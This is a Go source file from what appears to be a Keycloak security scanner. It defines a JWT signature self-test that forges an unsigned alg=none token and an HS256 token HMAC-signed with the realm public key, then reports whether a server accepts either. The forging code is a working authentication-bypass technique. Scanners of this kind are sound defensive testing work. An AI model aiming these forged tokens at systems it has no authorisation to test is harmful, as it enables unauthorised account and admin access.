package checks

import (
	"context"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"math/big"
	"strings"

	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/model"
	"github.com/hakanyavuz/keyclohack/internal/module"
)

// jwtSelfTest performs a read-only validation self-test using the token the
// scanner already holds (supplied admin token or brute-forced credential). It
// checks whether the resource server accepts an unsigned token ("alg":"none")
// or an HS256 token signed with the realm's public key (algorithm confusion).
// No password, user or client state is changed; tokens are never stored in the
// report.
type jwtSelfTest struct{ module.Base }

func (m *jwtSelfTest) Info() module.Info {
	return module.Info{
		ID:          "core-jwt-signature-selftest",
		Name:        "JWT signature validation self-test",
		Description: "Using the scanner's own access token, sends an unsigned (alg=none) token and an HS256 token signed with the realm public key to a read-only resource endpoint. Findings are reported only when the server accepts a forged token.",
		Severity:    model.Critical,
		Category:    "auth",
		Tags:        []string{"keycloak", "jwt", "authentication", "authenticated", "token-validation"},
		References: []string{
			"https://www.rfc-editor.org/rfc/rfc8725",
			"https://www.rfc-editor.org/rfc/rfc9700",
			"https://portswigger.net/web-security/jwt",
		},
		Remediation: "Pin the expected signing algorithm and key on the resource server, reject alg=none, never use a public key as an HMAC secret and validate iss/aud/exp on every request.",
		Source:      "native",
	}
}

func (m *jwtSelfTest) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	return m.runWithToken(ctx, tc, strings.TrimSpace(tc.Target.AdminToken))
}

// runWithToken performs the signature self-test with an explicit token. It is
// also used by the --self flow with the self-registered user's token.
func (m *jwtSelfTest) runWithToken(ctx context.Context, tc *module.Context, token string) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	token = strings.TrimSpace(token)
	parts := strings.Split(token, ".")
	if token == "" || len(parts) != 3 {
		return nil, nil
	}
	payloadJSON, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(parts[1], "="))
	if err != nil {
		return nil, nil
	}
	var claims map[string]any
	if json.Unmarshal(payloadJSON, &claims) != nil {
		return nil, nil
	}
	issuer, _ := claims["iss"].(string)
	if issuer == "" {
		return nil, nil
	}
	issuer = strings.TrimRight(issuer, "/")
	validationURLs := []string{issuer + "/protocol/openid-connect/userinfo"}
	if adminURL := tc.Target.URL("/admin/realms"); adminURL != "" {
		validationURLs = append(validationURLs, adminURL)
	}
	validationURL := ""
	for _, endpoint := range validationURLs {
		if status := m.tokenStatus(ctx, tc, endpoint, token); status == 200 {
			validationURL = endpoint
			break
		}
	}
	if validationURL == "" {
		return nil, nil
	}
	var findings []*model.Finding
	report := func(variant, description string) {
		f := tc.NewFinding(m.Info())
		f.ID = m.Info().ID + "-" + variant
		f.Name = "JWT signature validation bypass: " + description
		f.Severity = model.Critical
		f.Confidence = model.Certain
		f.Endpoint = validationURL
		f.Evidence = "a read-only request with a forged token variant (" + variant + ") was accepted by " + validationURL + "; the original token was not modified and no state was changed"
		findings = append(findings, f)
	}
	// Variant 1: alg=none, empty signature.
	noneHeader := []byte("{\"alg\":\"none\",\"typ\":\"JWT\"}")
	unsigned := base64.RawURLEncoding.EncodeToString(noneHeader) + "." + base64.RawURLEncoding.EncodeToString(payloadJSON) + "."
	if m.tokenStatus(ctx, tc, validationURL, unsigned) == 200 {
		report("alg-none", "the server accepted an unsigned token with alg=none")
	}
	// Variant 2: HS256 signed with the realm public key (algorithm confusion).
	if secret := m.publicKeyHMACSecret(ctx, tc, issuer); len(secret) > 0 {
		forged := m.hmacToken(secret, issuer, payloadJSON)
		if forged != "" && m.tokenStatus(ctx, tc, validationURL, forged) == 200 {
			report("hs256-public-key-confusion", "the server accepted an HS256 token HMAC-signed with the realm public key")
		}
	}
	return findings, nil
}

func (m *jwtSelfTest) tokenStatus(ctx context.Context, tc *module.Context, endpoint, token string) int {
	resp, err := tc.HTTP.Get(ctx, endpoint,
		httpclient.WithNoCache(),
		httpclient.WithFollowRedirects(false),
		httpclient.WithHeader("Authorization", "Bearer "+token),
		httpclient.WithHeader("Accept", "application/json"))
	if err != nil || resp == nil {
		return 0
	}
	return resp.Status
}

func (m *jwtSelfTest) publicKeyHMACSecret(ctx context.Context, tc *module.Context, issuer string) []byte {
	resp, err := tc.HTTP.Get(ctx, issuer+"/protocol/openid-connect/certs", httpclient.WithNoCache())
	if err != nil || resp == nil || resp.Status != 200 {
		return nil
	}
	var doc struct {
		Keys []map[string]any `json:"keys"`
	}
	if json.Unmarshal(resp.Body, &doc) != nil {
		return nil
	}
	for _, key := range doc.Keys {
		if kty, _ := key["kty"].(string); !strings.EqualFold(kty, "RSA") {
			continue
		}
		if x5c, ok := key["x5c"].([]any); ok && len(x5c) > 0 {
			if certB64, ok := x5c[0].(string); ok {
				if der, err := base64.StdEncoding.DecodeString(certB64); err == nil {
					return der
				}
			}
		}
		nRaw, _ := key["n"].(string)
		eRaw, _ := key["e"].(string)
		if nRaw == "" || eRaw == "" {
			continue
		}
		nBytes, err1 := base64.RawURLEncoding.DecodeString(strings.TrimRight(nRaw, "="))
		eBytes, err2 := base64.RawURLEncoding.DecodeString(strings.TrimRight(eRaw, "="))
		if err1 != nil || err2 != nil {
			continue
		}
		pub := &rsa.PublicKey{N: new(big.Int).SetBytes(nBytes), E: int(new(big.Int).SetBytes(eBytes).Int64())}
		if der, err := x509.MarshalPKIXPublicKey(pub); err == nil {
			return der
		}
	}
	return nil
}

func (m *jwtSelfTest) hmacToken(secret []byte, issuer string, payload []byte) string {
	header, err := json.Marshal(map[string]any{"alg": "HS256", "typ": "JWT"})
	if err != nil {
		return ""
	}
	signingInput := base64.RawURLEncoding.EncodeToString(header) + "." + base64.RawURLEncoding.EncodeToString(payload)
	mac := hmac.New(sha256.New, secret)
	_, _ = mac.Write([]byte(signingInput))
	return signingInput + "." + base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
}
